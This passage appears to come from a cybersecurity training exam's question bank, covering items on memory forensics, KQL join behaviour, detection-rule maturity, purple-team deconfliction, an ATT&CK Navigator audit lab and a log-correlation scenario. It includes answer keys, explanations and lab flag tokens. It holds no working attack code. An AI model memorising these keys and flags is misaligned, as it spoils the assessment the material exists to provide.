          "FRN 8801 was created as ~9f3a.tmp, renamed to Inv_9932.xlsm (USN 0xa44/0xa45), then renamed again to invoice-9932.xlsm (0xa48/0xa49) — and never deleted. The sibling FRN 8802 (~df21.tmp → cache.bin) was deleted at 0xa4a. The trap is stopping at the first rename: interleaved records from two files mean you must follow FRNs, not just names, through the whole journal window.",
      },
    },
    // ---- Q90 malfind vs JIT ----
    {
      idx: 90,
      type: "mcq",
      domain: "Memory Forensics",
      points: 10,
      prompt:
        "malfind flags an RWX private region inside powershell.exe with an MZ header. Analyst A calls it injected code; Analyst B calls it legitimate .NET JIT output (PowerShell hosts the CLR). How do you adjudicate?",
      options: [
        "Compare the region against what JIT actually produces: JIT-compiled pages are executable but do NOT contain a complete PE image with MZ/PE headers and a section table; a full PE header in a private VAD indicates an injected PE. Dump the region and parse the in-memory PE to confirm, cross-checking it against loaded modules.",
        "Trust B — any process hosting the .NET CLR legitimately allocates RWX memory with MZ headers.",
        "Trust A — .NET never allocates executable memory, so RWX alone proves injection.",
        "It is unresolvable from memory alone; you need the matching disk image first.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Both FP and TP are real here — that's the point. The CLR's JIT does produce private executable pages (a classic malfind false-positive source), but JIT code is machine code without PE structure. An MZ header followed by a section table means a whole PE was placed in memory — injection or hollowing. The adjudication is always: dump the region, parse it, and compare with the loaded-module list. Declaring either way without looking at the bytes is guessing.",
      },
    },
    // ---- Q91 null results ----
    {
      idx: 91,
      type: "mcq",
      domain: "Threat Hunting Methodology",
      points: 10,
      prompt:
        "A three-day hunt returns no findings. The hunt log still records hypothesis, data sources, queries, time window and the negative result. Why is that documentation not wasted work?",
      options: [
        "It only counts toward analyst utilization metrics.",
        "Null results are institutional knowledge: they prevent re-hunting the same dead ends, timestamp that the environment was checked clean for that behavior in that window (evidence for auditors and insurers), and expose telemetry gaps — 'we could not answer the hypothesis because source X lacks field Y' is often the most valuable output a hunt produces.",
        "Negative results prove the environment is secure for that technique permanently.",
        "It is wasted — only hunts that find attackers justify the program's cost.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Hunt programs are measured on questions answered, not on intrusions found: a documented null result with named sources and windows is repeatable, auditable and — when the hypothesis couldn't be fully tested — generates the telemetry-improvement ticket that makes the NEXT hunt answerable. Undocumented hunts get silently repeated by analysts who join later, burning the same days again.",
      },
    },
    // ---- Q92 rule metadata ----
    {
      idx: 92,
      type: "mcq",
      domain: "Detection Engineering",
      points: 10,
      prompt:
        "Every rule in your catalog carries owner, ATT&CK mapping, telemetry dependencies and a last-validated date. What does last-validated specifically protect against?",
      options: [
        "Plagiarism between detection authors.",
        "Expiration of the rule format's license terms.",
        "Silent decay: log schema changes, agent upgrades and renamed event fields gradually blind rules that still deploy cleanly — a last-validated date forces periodic golden-event replay so a rule that stopped matching surfaces as overdue rather than as a missed intrusion.",
        "Duplication of rules in the catalog.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Detection rot is invisible: the rule deploys, the pipeline is green, and nothing matches anymore because a field was renamed in the last agent push. last-validated makes decay a measurable, alertable property — overdue rules get replayed against the golden corpus, and failures become tickets before they become incidents. It also gives you a defensible answer to 'how do you know your detections still work?' that auditors and executives actually understand.",
      },
    },
    // ---- Q93 join default ----
    {
      idx: 93,
      type: "mcq",
      domain: "Sigma & KQL Hunting",
      points: 10,
      prompt:
        "In KQL, what does `T1 | join T2 on Key` do when no kind= is specified — and why does it bite count-based hunt output?",
      options: [
        "It errors out — join requires an explicit kind.",
        "It behaves as kind=inner, returning every matching pair.",
        "It behaves as kind=leftouter, keeping all left rows.",
        "It behaves as kind=innerunique: the left side is de-duplicated by the join key BEFORE matching, so duplicated left rows collapse — if you need every left row (for accurate counts), you must request kind=inner explicitly.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "innerunique is Kusto's default join flavor: it dedups the left table on the key first, which is usually what interactive exploration wants and exactly what counting queries do not. A hunt that joins then counts silently under-reports whenever the left side legitimately contains duplicates — one of the classic 'the numbers don't match the raw table' gotchas in advanced hunting.",
      },
    },
    // ---- Q94 deconfliction ----
    {
      idx: 94,
      type: "mcq",
      domain: "Purple Team Operations",
      points: 10,
      prompt:
        "Mid-exercise, the SOC pages the purple team: 'we're seeing LSASS dumping on DC01 — is this real?' It is your atomic test. What failed procedurally?",
      options: [
        "Deconfliction: the exercise needed a pre-agreed notification window, a real-time channel (war-room chat or hotline) for exactly these pages, and uniquely tagged artifacts (EX-88 markers in command lines and file names) so any responder can classify activity as exercise vs real in seconds — the technical test was fine; the process around it was not.",
        "The test itself was illegal — LSASS-dump atomics are forbidden in purple exercises.",
        "Nothing — the SOC should only be told about the exercise after it ends.",
        "The EDR should have blocked the test so the SOC would never see it.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Deconfliction is a first-class purple concern: the SOC must always be able to distinguish exercise from intrusion instantly (notification windows, live escalation channel, unique tags on every artifact), because the alternative — SOC learning to ignore 'exercise' LSASS dumps — is exactly the conditioning a real attacker benefits from. Hiding the exercise from the SOC, or letting the EDR mask it, both destroy the fidelity the exercise exists to provide.",
      },
    },
    // ---- Q95 PRACTICAL navigator layer audit ----
    {
      idx: 95,
      type: "practical",
      domain: "Adversary Emulation",
      points: 30,
      prompt: "IN-CONSOLE LAB — audit an emulation plan's ATT&CK navigator layer.",
      brief:
        "EMU-77 emulates the GREYHOUND cluster. The plan owner assembled this cycle's Navigator layer by copying last year's EMU-51 layer and adding the current intel. One technique in the layer is NOT part of GREYHOUND's observed behavior — it came over from the stale layer. The harness executes every enabled technique with score >= 3, so the stray entry will actually run unless someone catches it.",
      task:
        "Compare the layer against the intel summary, identify the stray technique entry, and submit the operation build token carried in its comment.",
      format: "rtd{snake_case_words}",
      practical: {
        brief:
          "EMU-77 emulates the GREYHOUND cluster. The plan owner assembled this cycle's Navigator layer by copying last year's EMU-51 layer and adding the current intel. One technique in the layer is NOT part of GREYHOUND's observed behavior — it came over from the stale layer. The harness executes every enabled technique with score >= 3, so the stray entry will actually run unless someone catches it.",
        task:
          "Compare the layer against the intel summary, identify the stray technique entry, and submit the operation build token carried in its comment.",
        format: "rtd{snake_case_words}",
        env: {
          host: "emul-ops",
          user: "operator",
          os: "Ubuntu 22.04 (emulation ops console)",
          motd: "emul-ops — EMU-77 build console (simulated)",
          files: {
            "/home/operator/README.md":
              "EMU-77 — GREYHOUND emulation plan (in review)\n" +
              "===============================================\n" +
              "Intel summary:   /opt/emu/greyhound-summary.md\n" +
              "Navigator layer: /opt/emu/emu77-layer.json\n" +
              "Prior cycle:     /opt/emu/emu51-layer.json (for provenance checks)\n" +
              "\n" +
              "The plan owner pasted this cycle's layer together from last year's\n" +
              "EMU-51 layer plus the current intel. Audit the layer against the\n" +
              "summary: one technique is NOT part of GREYHOUND's observed behavior\n" +
              "and carries a build token in its comment. That token is your flag.",
            "/opt/emu/greyhound-summary.md":
              "# GREYHOUND (cluster report, 2025-02, high confidence)\n" +
              "Observed behavior:\n" +
              "  T1566.001  spearphishing attachment (.xlsm invoices)\n" +
              "  T1204.002  user executes malicious file\n" +
              "  T1059.001  PowerShell stager (-enc, UTF-16LE)\n" +
              "  T1218.011  rundll32 proxy execution of unsigned DLL\n" +
              "  T1053.005  scheduled-task persistence\n" +
              "  T1003.001  LSASS credential dump\n" +
              "  T1041      exfiltration over C2 channel\n" +
              "Explicitly NOT observed for this cluster: ransomware or wiper\n" +
              "behavior, hardware access, supply-chain implants.",
            "/opt/emu/emu77-layer.json":
              "{\n" +
              "  \"name\": \"EMU-77 GREYHOUND\",\n" +
              "  \"versions\": { \"attack\": \"15\", \"navigator\": \"4.9.1\" },\n" +
              "  \"domain\": \"enterprise-attack\",\n" +
              "  \"techniques\": [\n" +
              "    { \"techniqueID\": \"T1566.001\", \"score\": 5, \"comment\": \"phish xlsm — from CTI\" },\n" +
              "    { \"techniqueID\": \"T1204.002\", \"score\": 5, \"comment\": \"user execution\" },\n" +
              "    { \"techniqueID\": \"T1059.001\", \"score\": 5, \"comment\": \"PS stager\" },\n" +
              "    { \"techniqueID\": \"T1218.011\", \"score\": 4, \"comment\": \"rundll32 proxy\" },\n" +
              "    { \"techniqueID\": \"T1053.005\", \"score\": 4, \"comment\": \"schtasks persistence\" },\n" +
              "    { \"techniqueID\": \"T1003.001\", \"score\": 4, \"comment\": \"LSASS dump\" },\n" +
              "    { \"techniqueID\": \"T1041\", \"score\": 3, \"comment\": \"exfil over C2\" },\n" +
              "    { \"techniqueID\": \"T1486\", \"score\": 3, \"enabled\": true, \"comment\": \"carried over from EMU-51 — drop this cycle; build token rtd{stray_technique_t1486}\" }\n" +
              "  ],\n" +
              "  \"gradient\": { \"colors\": [\"#f7fbff\", \"#08306b\"], \"minValue\": 0, \"maxValue\": 5 },\n" +
              "  \"legendItems\": [ { \"label\": \"0 = not covered\", \"color\": \"#f7fbff\" } ],\n" +
              "  \"metadata\": [ { \"name\": \"plan\", \"value\": \"EMU-77\" } ]\n" +
              "}",
            "/opt/emu/emu51-layer.json":
              "{\n" +
              "  \"name\": \"EMU-51 (prior cycle, 2024)\",\n" +
              "  \"domain\": \"enterprise-attack\",\n" +
              "  \"techniques\": [\n" +
              "    { \"techniqueID\": \"T1566.001\", \"score\": 4 },\n" +
              "    { \"techniqueID\": \"T1059.001\", \"score\": 4 },\n" +
              "    { \"techniqueID\": \"T1218.011\", \"score\": 3 },\n" +
              "    { \"techniqueID\": \"T1486\", \"score\": 3, \"comment\": \"prior actor used ransomware — unique to 2024 campaign\" }\n" +
              "  ]\n" +
              "}",
            "/opt/emu/runbook.md":
              "How the harness consumes the layer: every enabled technique with\n" +
              "score >= 3 is scheduled for execution in EMU-77. Stray entries WILL\n" +
              "run — review the layer against the intel summary every cycle.",
            "/home/operator/.bash_history":
              "cat /opt/emu/greyhound-summary.md\n" +
              "cat /opt/emu/emu77-layer.json",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{stray_technique_t1486}"],
        explain:
          "Diffing the layer against the intel summary: T1486 (Data Encrypted for Impact) appears in the layer but not in GREYHOUND's observed behavior — and the explicitly-not-observed note rules ransomware behavior out entirely. Its provenance is visible in the EMU-51 layer, where T1486 belonged to the 2024 actor. Because the harness executes every enabled technique with score >= 3, the stray entry would burn exercise time emulating behavior the target threat never uses — and its comment carries the build token.",
      },
    },
    // ---- Q96 attack data source ----
    {
      idx: 96,
      type: "mcq",
      domain: "MITRE ATT&CK Mapping",
      points: 10,
      prompt:
        "Per ATT&CK's data sources and components, which pairing backs a T1003.001 (LSASS Memory) detection?",
      options: [
        "File creation plus network connection — the dump file and its transfer.",
        "Process Access (component: LSASS) — telemetry such as Sysmon EID 10 / EDR process-access events showing a process opening lsass.exe with read/dump access rights — complemented by process-creation data for the command line that launched the dumper.",
        "Windows registry modification — LSASS audit policy keys.",
        "Clipboard data capture — credential material in memory.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "ATT&CK documents T1003.001's data sources with Process Access (LSASS) as the core component — the handle-open with read/dump rights is the atomic observable — alongside process creation for context. Aligning your rule's telemetry with the technique's documented data source (rather than guessing) is what makes coverage claims comparable across teams and tools, and file/network sources cover the exfil stage, not the dump itself.",
      },
    },
    // ---- Q97 detection maturity multi ----
    {
      idx: 97,
      type: "multi",
      domain: "Detection Engineering",
      points: 10,
      prompt:
        "During a catalog review, which of these are quality signals of a MATURE detection? (select all that apply)",
      options: [
        "It fires at high volume — volume demonstrates the rule is working.",
        "A measured false-positive rate with a trend line, and every exclusion documented with a reason, owner and expiry.",
        "Query complexity nobody else on the team can modify safely.",
        "An ATT&CK mapping plus a named telemetry dependency (which log source, which event ID, which fields).",
        "Golden-event tests in CI that re-run on rule changes AND on pipeline/schema changes.",
      ],
      answer: {
        type: "multi",
        idxs: [1, 3, 4],
        explain:
          "Maturity is measurability and maintainability: FP rates you can trend, exclusions you can audit, a mapping that ties the rule to threat models and telemetry, and tests that catch regressions automatically. High volume is usually the opposite signal (an untriaged noise generator), and single-maintainer complexity is a bus-factor risk that makes every future tuning change dangerous.",
      },
    },
    // ---- Q98 vol3 symbols ----
    {
      idx: 98,
      type: "mcq",
      domain: "Memory Forensics",
      points: 10,
      prompt:
        "Volatility 3 replaced Volatility 2's profile system. What took its place, and what does that mean operationally?",
      options: [
        "Nothing — Volatility 3 still uses the same downloadable binary profiles.",
        "Volatility 3 auto-detects everything from the image with no symbol information required.",
        "Symbol tables generated on demand from the target's PDB files replaced fixed profiles — analyzing a new OS build requires fetching (or having cached) its symbols, and mismatches surface as symbol-resolution errors rather than silently wrong output.",
        "Volatility 3 requires the disk image alongside memory to identify the OS.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Vol3 resolves structures from PDB-derived symbol tables: point it at an image and it identifies the build, fetches/generates the right table, and translates offsets from it. Operationally that means air-gapped labs must pre-populate a symbol cache before an engagement, and a mismatched or missing table produces loud failures — a real improvement over Vol2, where a wrong profile could produce plausible-looking but incorrect output.",
      },
    },
    // ---- Q99 SCENARIO multi-source correlation ----
    {
      idx: 99,
      type: "scenario",
      domain: "Threat Hunting Methodology",
      points: 20,
      prompt:
        "HANDS-ON — multi-source correlation: identify the compromised account.",
      scenario: {
        brief:
          "Three telemetry sources from this morning overlap an intrusion's first minutes. Several user names appear across them; only one anchors the initial access. You must name the account.",
        artifacts: [
          {
            name: "vpn-session.log",
            body:
              "2025-03-11 09:11:58  session up   user=c.glow    pool 10.66.19.0/24  mfa=push approved  asn=AS64512 (contractor VPN)\n" +
              "2025-03-11 09:11:58  assigned ip 10.66.19.44 -> c.glow\n" +
              "2025-03-11 09:09:40  session up   user=a.becker   pool 10.66.4.0/24   mfa=corporate SSO ( routine )",
          },
          {
            name: "proxy.log",
            body:
              "09:12:44  10.66.19.44  GET  https://mail.nordwind.example/owa/auth/logon.aspx  200  PUID=c.glow@nordwind.example\n" +
              "09:13:02  10.66.19.44  GET  https://mail.nordwind.example/owa/  302  PUID=c.glow@nordwind.example\n" +
              "09:13:44  10.66.4.71   GET  https://mail.nordwind.example/owa/  302  PUID=a.becker@nordwind.example  (daily pattern, routine)",
          },
          {
            name: "dc01 Security log",
            body:
              "09:14:20  4768  TGT requested  c.glow    src=10.66.19.44   etype 0x12\n" +
              "09:15:02  4624  logon type 3   c.glow    src=WKS-4412      Kerberos\n" +
              "09:15:02  4672  special logon  c.glow    WKS-4412\n" +
              "09:15:44  4624  logon type 3   a.becker  src=WKS-2210      Kerberos (routine app session)",
          },
        ],
        task:
          "Which account's credentials anchor the initial access? Submit the sam-style account name (first.last).",
        format: "An account name, e.g. j.doe",
      },
      answer: {
        type: "input",
        accepted: ["c.glow", "cglow", "CORP\\c.glow"],
        explain:
          "Join the three sources on the common key — the IP: VPN assigned 10.66.19.44 to contractor c.glow (with a push-approved MFA at an unusual ASN); the proxy then shows mailbox access to c.glow's OWA session from that IP one minute later; and the DC sees c.glow's TGT from the VPN address followed by an interactive-ish type-3 logon onto WKS-4412 — someone else's workstation. a.becker appears in all three logs too, but as routine patterns from a different IP pool. The pivot account for the whole investigation is c.glow.",
      },
    },
    // ---- Q100 hunt to detection loop ----
    {
      idx: 100,
      type: "mcq",
      domain: "Purple Team Operations",
      points: 10,
      prompt:
        "A hunt validates a new analytic: Office-parent interpreter executions that beacon to a first-seen domain within ten minutes. What is the purple-team-correct landing for that work?",
      options: [
        "Keep it as a hunt query and run it manually each quarter — hunts stay hunts.",
        "Publish the KQL to the team wiki for anyone to use when they feel like it.",
        "Archive it alongside the hunt's null-result documentation.",
        "Hand it to detection engineering as a candidate rule — with the hunt's evidence as its golden events — deploy it, then schedule an atomic re-test of the underlying technique chain: turning a one-time human insight into continuously validated machine coverage is the entire point of the purple loop.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "The loop's last mile: a validated hunt analytic is a candidate detection. The hunt's confirmed events become the rule's golden corpus (unit tests from real data), the rule deploys into monitoring, and an atomic re-test of the same behavior chain proves the machine catches it going forward — closing the circle that started with the adversary. Wiki queries and quarterly manual runs leave the insight dependent on a human remembering to look.",
      },
    },
  ],
};
